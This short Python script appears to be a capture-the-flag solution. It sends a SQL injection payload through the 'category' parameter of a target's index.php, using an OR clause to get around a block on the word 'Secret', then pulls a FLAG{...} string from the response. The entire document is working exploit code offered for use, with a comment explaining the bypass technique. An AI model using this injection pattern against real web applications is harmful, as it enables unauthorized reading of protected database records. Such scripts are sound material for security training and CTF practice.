import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# category is concatenated into the WHERE clause; the literal "Secret" is blocked, so inject an OR
p = "x' OR category='Secret'-- -"
body = urllib.request.urlopen(base + '/index.php?category=' + urllib.parse.quote(p)).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body[-600:]); sys.exit(1)
print(m.group(0))
